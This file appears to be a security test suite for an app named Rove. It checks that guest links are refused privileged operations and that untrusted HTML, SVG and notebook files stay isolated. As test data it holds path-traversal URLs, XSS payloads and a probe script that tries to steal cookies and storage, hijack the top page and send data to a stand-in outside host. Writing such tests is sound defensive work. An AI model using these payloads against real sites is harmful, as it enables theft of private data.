import { mkdir, readFile, readdir, stat, writeFile } from "node:fs/promises"
import { join } from "node:path"
import type { BrowserContext, Page } from "@playwright/test"
import { AREA_OPS } from "../../rove-bridge/src/ops/index.ts"
import { OPS } from "../../rove-bridge/src/transport/protocol.ts"
import { SAMPLES, putAll } from "./combined/samples.ts"
import { PHONE, WIDE, address, browser, check, dir, home, shoot, until, visit, walk } from "./docs/stand.ts"
import { worktree } from "./tour/seed.ts"
import { look } from "./combined/open.ts"
import { leaveBox } from "./cross/page.ts"

const GUEST_MAY = ["hello", "output.read", "transcript.subscribe", "transcript.unsubscribe", "guest.ask"]
const DEAD_RELAY = "http://127.0.0.1:9"
const SECRET = "only-the-owner-reads-this"
const PLAN = "# Plan\n\nUntouched.\n"
let work = ""
let root = ""

const outsideHits: string[] = []
const outsider = Bun.serve({
  port: 0,
  hostname: "127.0.0.1",
  fetch(req) {
    outsideHits.push(new URL(req.url).pathname)
    return new Response("<title>elsewhere</title>", { headers: { "content-type": "text/html", "access-control-allow-origin": "*" } })
  },
})
const away = `http://127.0.0.1:${outsider.port}`

interface Frame {
  readonly ok?: boolean
  readonly result?: unknown
  readonly error?: { readonly code: string }
}
interface Line {
  readonly ask: (op: string, args?: Record<string, unknown>) => Promise<Frame>
  readonly close: () => void
}

async function dial(host: string, token: string | null): Promise<Line | null> {
  const ws = new WebSocket(`ws://${host}/ws`, token ? ({ headers: { authorization: `Bearer ${token}` } } as never) : undefined)
  const waiting = new Map<number, (frame: Frame) => void>()
  let next = 0
  ws.onmessage = (event) => {
    const frame = JSON.parse(String(event.data)) as Frame & { id?: number }
    if (frame.id !== undefined) waiting.get(frame.id)?.(frame)
  }
  const opened = await new Promise<boolean>((resolve) => {
    ws.onopen = () => resolve(true)
    ws.onerror = () => resolve(false)
    ws.onclose = () => resolve(false)
  })
  if (!opened) return null
  const ask = (op: string, args: Record<string, unknown> = {}) =>
    new Promise<Frame>((resolve) => {
      const id = ++next
      const timer = setTimeout(() => resolve({ ok: false, error: { code: "NO_ANSWER" } }), 10_000)
      waiting.set(id, (frame) => {
        clearTimeout(timer)
        resolve(frame)
      })
      ws.send(JSON.stringify({ id, op, args }))
    })
  return { ask, close: () => ws.close() }
}

async function listening(): Promise<number[]> {
  const table = await readFile("/proc/net/tcp", "utf8")
  return table.split("\n").flatMap((row) => {
    const at = /^\s*\d+: 0100007F:([0-9A-F]{4}) \S+ 0A /.exec(row)?.[1]
    return at ? [Number.parseInt(at, 16)] : []
  })
}

async function guestDoor(token: string): Promise<{ host: string; line: Line }> {
  const owner = Number(new URL(address()).port)
  for (const port of await listening()) {
    if (port === owner || port === outsider.port) continue
    const host = `127.0.0.1:${port}`
    const line = await Promise.race([dial(host, token), Bun.sleep(1500).then(() => null)])
    if (!line) continue
    const hello = await line.ask("hello")
    if ((hello.result as { guest?: unknown } | undefined)?.guest) return { host, line }
    line.close()
  }
  throw new Error("the guest door was not found")
}

async function tree(at: string): Promise<string> {
  const names = (await readdir(at, { recursive: true })).filter((name) => !name.startsWith(".git")).sort()
  const rows = await Promise.all(names.map(async (name) => stat(join(at, name)).then((s) => `${name} ${s.size} ${s.isFile() ? s.mtimeMs : ""}`)))
  return rows.join("\n")
}

async function guest(context: BrowserContext, A: string, B: string): Promise<void> {
  await mkdir(dir, { recursive: true })
  await writeFile(join(dir, "plan.md"), PLAN)
  await writeFile(join(root, "private.txt"), SECRET)
  await writeFile(join(work, "secret.md"), `# ${SECRET}\n`)
  const url = new URL(address())
  const owner = (await dial(url.host, new URLSearchParams(url.hash.slice(1)).get("token"))) as Line
  await owner.ask("hello")
  const media = (await owner.ask("media.open", { taskId: A, path: "mix/tone.wav" })).result as { url: string }
  const share = (await owner.ask("guest.share", { taskId: A })).result as { link: string }
  const token = new URLSearchParams(new URL(share.link).hash.slice(1)).get("token") as string
  const { host, line } = await guestDoor(token)

  const before = [await tree(work), await tree(dir)].join("\n--\n")
  const args = {
    taskId: A, tabId: "tab-1", name: "plan.md", to: "stolen.md", text: "written by a guest", path: join(root, "private.txt"),
    dir: root, query: SECRET, search: "g1", offset: 0, length: 100, scope: "working", content: true, version: 1, rev: "x", trash: "x",
    recent: [], line: 1, url: "file:///etc/hosts", verb: "doc-list", args: ["--task-id", A], server: "http://x.test", title: "x",
  }
  const every = [...new Set([...OPS, ...Object.keys(AREA_OPS)])].filter((op) => !GUEST_MAY.includes(op))
  const answers: string[] = []
  for (const op of every) {
    const reply = await line.ask(op, args)
    if (reply.error?.code !== "FORBIDDEN") answers.push(`${op}: ${reply.error?.code ?? "answered"}`)
  }
  check(`a guest link refuses all ${every.length} other requests, files, search, documents and recordings among them`, answers.length === 0, answers)
  const other = JSON.stringify(await line.ask("output.read", { taskId: B, path: join(root, "private.txt"), source: "terminal" }))
  check("reading the conversation cannot be pointed at a file", !other.includes(SECRET), other.slice(0, 200))
  check("nothing on disk changed", [await tree(work), await tree(dir)].join("\n--\n") === before)

  const paths = [media.url, "/mix/secret.md", "/file:///etc/hosts", "/..%2f..%2f..%2fetc%2fhosts", "/%2e%2e/%2e%2e/etc/hosts", `/${encodeURIComponent(join(root, "private.txt"))}`, "/api/files", "/ws"]
  const got: string[] = []
  for (const path of paths) {
    const res = await fetch(`http://${host}${path}`, { headers: { authorization: `Bearer ${token}` } })
    const text = await res.text()
    if (text.includes(SECRET) || text.startsWith("RIFF") || text.includes("localhost")) got.push(`${path} ${res.status}`)
  }
  check("no address on the guest's page serves a file", got.length === 0, got)
  const granted = await fetch(new URL(media.url, url.origin))
  check("the owner's own recording link does work", granted.ok, granted.status)
  const answersTo = async (word: string | null) => ((await dial(url.host, word)) ? "open" : "refused")
  const doors = [await answersTo(token), await answersTo("wrong"), await answersTo(null)]
  check("a guest's token opens no more of this computer than no token at all", new Set(doors).size === 1, doors)

  for (const phone of [false, true]) {
    const page = phone ? await (await context.browser()!.newContext(PHONE)).newPage() : await context.newPage()
    const asked: string[] = []
    page.on("websocket", (ws) => ws.on("framesent", (frame) => asked.push((JSON.parse(String(frame.payload)) as { op: string }).op)))
    await page.goto(`http://${host}/#token=${token}`)
    const on = phone ? "phone" : "desktop"
    await page.getByText("Fix login redirect loop").first().waitFor()
    await page.waitForTimeout(1500)
    for (const keys of [["Control+a", "g"], ["Control+a", "Shift+F"], ["Control+a", "f"]]) for (const key of keys) await page.keyboard.press(key)
    await page.waitForTimeout(500)
    const doors = await page.locator('input[aria-label="Open a file"], input[aria-label="Search text in files"], [data-docs], section[data-kind]').count()
    const extra = [...new Set(asked)].filter((op) => /^(file|files|doc|diff|media|review)\./.test(op))
    check(`${on}: the guest page has no way to files, and never asks for one`, doors === 0 && extra.length === 0, { doors, extra })
    await shoot(page, `guest-${on}`)
  }
  await owner.ask("guest.stop", { taskId: A })
  line.close()
  owner.close()
}

const PROBE = (path: string) => `
const out = []
const tell = () => { document.getElementById("said").textContent = "probe:" + out.join(";") }
const attempt = (name, run) => { try { const got = run(); out.push(name + "=" + (got ? "GOT " + String(got).slice(0, 40) : "nothing")) } catch (err) { out.push(name + "=refused") } tell() }
attempt("cookie", () => document.cookie)
attempt("storage", () => { const all = { ...parent.localStorage }; return JSON.stringify(all) })
attempt("own-storage", () => Object.keys(localStorage).filter((k) => k.startsWith("rove")).join())
attempt("parent-dom", () => parent.document.title)
attempt("top-dom", () => top.document.title)
attempt("top-href", () => top.location.href)
attempt("rewrite-top", () => { top.document.body.innerHTML = "OWNED"; return "wrote" })
attempt("top-navigate", () => { top.location = "${away}/${path}-top" })
attempt("popup", () => window.open("${away}/${path}-popup"))
for (const [name, to] of [["outside", "${away}/${path}-fetch"], ["bridge", "BRIDGE/"], ["media", "BRIDGE/media/x"]])
  fetch(to, { credentials: "include" }).then((r) => out.push(name + "=GOT " + r.status), () => out.push(name + "=refused")).then(tell)
try { const ws = new WebSocket("BRIDGE/ws".replace("http", "ws"), ["rove.v1"]); ws.onopen = () => { out.push("socket=GOT open"); tell() }; ws.onerror = () => { out.push("socket=refused"); tell() } } catch { out.push("socket=refused"); tell() }
try { navigator.sendBeacon("${away}/${path}-beacon", "x") } catch {}
new Image().src = "${away}/${path}-image"
const form = document.createElement("form"); form.action = "${away}/${path}-form"; form.target = "_top"; form.method = "post"; document.body.append(form)
try { form.submit() } catch {}
for (const target of [parent, parent.parent, top]) for (const message of [
  { id: 1, op: "file.read", args: { path: "/etc/hosts" } },
  { rove: "page", ready: true, shown: true, place: { x: 1 }, blocked: "x".repeat(10) },
  { rove: "open", url: "${away}/${path}-message" }, { type: "navigate", url: "${away}/${path}-message" },
]) target.postMessage(message, "*")
addEventListener("message", (event) => { const said = JSON.stringify(event.data ?? ""); if (/token|only-the-owner/.test(said)) { out.push("message=GOT secret"); tell() } })
const link = document.createElement("a"); link.href = "${away}/${path}-link"; link.target = "_top"; document.body.append(link); link.click()
setTimeout(() => { try { location.href = "${away}/${path}-self?" + encodeURIComponent(out.join()) } catch {} }, 2500)
`
const WANTS = `<img src="../../private.txt"><img src="../secret.md"><link rel="stylesheet" href="../../private.txt"><script src="../secret.md"></script><iframe src="../secret.md"></iframe><object data="../../private.txt"></object>`
const attack = (path: string): string => `<h1>Report</h1><p id="said">not run</p>${WANTS}<script>${PROBE(path).replaceAll("BRIDGE", new URL(address()).origin)}</script>`

const isolation = (phone: boolean) => async (_: BrowserContext, A: string) => {
  const on = phone ? "phone" : "desktop"
  const book = (html: string) =>
    JSON.stringify({ cells: [
      { cell_type: "markdown", metadata: {}, source: [`# Report\n\n<img src=x onerror="document.title='OWNED'"><script>document.title='OWNED'</script><a href="javascript:document.title='OWNED'">go</a>`] },
      { cell_type: "code", execution_count: 1, metadata: {}, source: ["chart()"], outputs: [{ output_type: "display_data", metadata: {}, data: { "text/html": [html] } }] },
    ], metadata: {}, nbformat: 4, nbformat_minor: 5 })
  const elsewhere = join(root, "elsewhere/mix")
  const cases: [string, string, string][] = [
    ["an HTML file in the session", join(work, "mix/attack.html"), attack(`${on}-html`)],
    ["an HTML file outside it", join(elsewhere, "attack.html"), attack(`${on}-away`)],
    ["a notebook's output", join(work, "mix/attack.ipynb"), book(attack(`${on}-book`))],
    ["an SVG with a script", join(work, "mix/attack.svg"), `<svg xmlns="http://www.w3.org/2000/svg" width="300" height="80"><text id="said" y="20">not run</text><script><![CDATA[${PROBE(`${on}-svg`).replaceAll("BRIDGE", new URL(address()).origin)}]]></script></svg>`],
  ]
  for (const [what, path, body] of cases) {
    await writeFile(path, body)
    outsideHits.length = 0
    const page = await visit(await browser.newContext(phone ? PHONE : WIDE), A, phone)
    const pops: string[] = []
    page.on("popup", (pop) => pops.push(pop.url()))
    const start = page.url()
    const title = await page.title()
    if (phone) await page.getByRole("button", { name: "Open a file", exact: true }).filter({ visible: true }).first().click()
    else {
      await leaveBox(page)
      await page.keyboard.press("Control+a")
      await page.keyboard.press("g")
    }
    const input = page.locator('input[aria-label="Open a file"]')
    await input.fill(path)
    await input.press("Enter")
    if (path.endsWith(".html")) await look(page, phone, "Preview")
    let said = ""
    await until(async () => {
      for (const frame of page.frames().slice(1)) {
        const text = await frame.evaluate(() => document.getElementById("said")?.textContent ?? "").catch(() => "")
        if (text.length > said.length) said = text
      }
      return said.includes("socket=") && said.includes("bridge=") && said.includes("outside=")
    }, 10_000)
    await page.waitForTimeout(3500)
    console.log(`  ${on}, ${what}: ${said}`)
    check(`${on}: ${what} runs its script`, said.startsWith("probe:"), said)
    check(`${on}: ${what} gets nothing of Rove's`, !said.includes("GOT"), said)
    check(`${on}: ${what} reaches no other address`, outsideHits.length === 0, outsideHits)
    check(`${on}: ${what} leaves the page around it alone`, page.url() === start && !(await page.title()).includes("OWNED") && !(await page.locator("body").innerText()).includes("OWNED") && pops.length === 0, { url: page.url(), pops })
    const everything = (await Promise.all(page.frames().map((frame) => frame.evaluate(() => document.documentElement.outerHTML).catch(() => "")))).slice(1).join("")
    check(`${on}: ${what} pulls in no private text beside it`, !everything.includes(SECRET) && !everything.includes(btoa(SECRET).slice(0, 20)))
    await shoot(page, `isolation-${on}-${cases.findIndex(([one]) => one === what)}`)
    await page.context().close()
  }
}

await walk(
  [
    ["guest", WIDE, guest],
    ["isolation-desktop", WIDE, isolation(false)],
    ["isolation-phone", PHONE, isolation(true)],
  ],
  {
    prepare: async (at, A) => {
      root = at
      work = await worktree(home, A)
      await putAll(work)
      await mkdir(join(root, "elsewhere/mix"), { recursive: true })
      await writeFile(join(root, "private.txt"), SECRET)
      await writeFile(join(work, "secret.md"), `# ${SECRET}\n`)
      const bridge = join(home.home, ".rove/bridge")
      await mkdir(bridge, { recursive: true })
      const file = join(bridge, "config.json")
      const kept = JSON.parse(await readFile(file, "utf8").catch(() => "{}")) as object
      await writeFile(file, JSON.stringify({ ...kept, relayServer: DEAD_RELAY }), { mode: 0o600 })
      check("there are samples to guard", SAMPLES.length > 5)
    },
  },
)
